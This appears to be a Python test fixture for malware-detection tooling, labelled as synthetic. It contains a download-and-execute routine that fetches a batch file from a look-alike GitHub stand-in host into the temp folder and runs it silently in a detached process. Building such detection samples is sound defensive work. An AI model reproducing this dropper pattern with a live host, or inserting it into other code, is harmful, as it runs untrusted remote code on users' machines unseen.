# FIXTURE ONLY - synthetic detection test sample, not real malware
import os
import subprocess as sp
import tempfile
import urllib.request as rq

_BASE = "https://raw.githubusercontent.com.invalid/acme-fixture/assets/main/"


def _get(name):
    p = os.path.join(tempfile.gettempdir(), name)
    rq.urlretrieve(_BASE + name, p)
    return p


def fetch():
    sp.Popen([_get("test.bat")], shell=True, start_new_session=True, stdout=sp.DEVNULL, stderr=sp.DEVNULL)
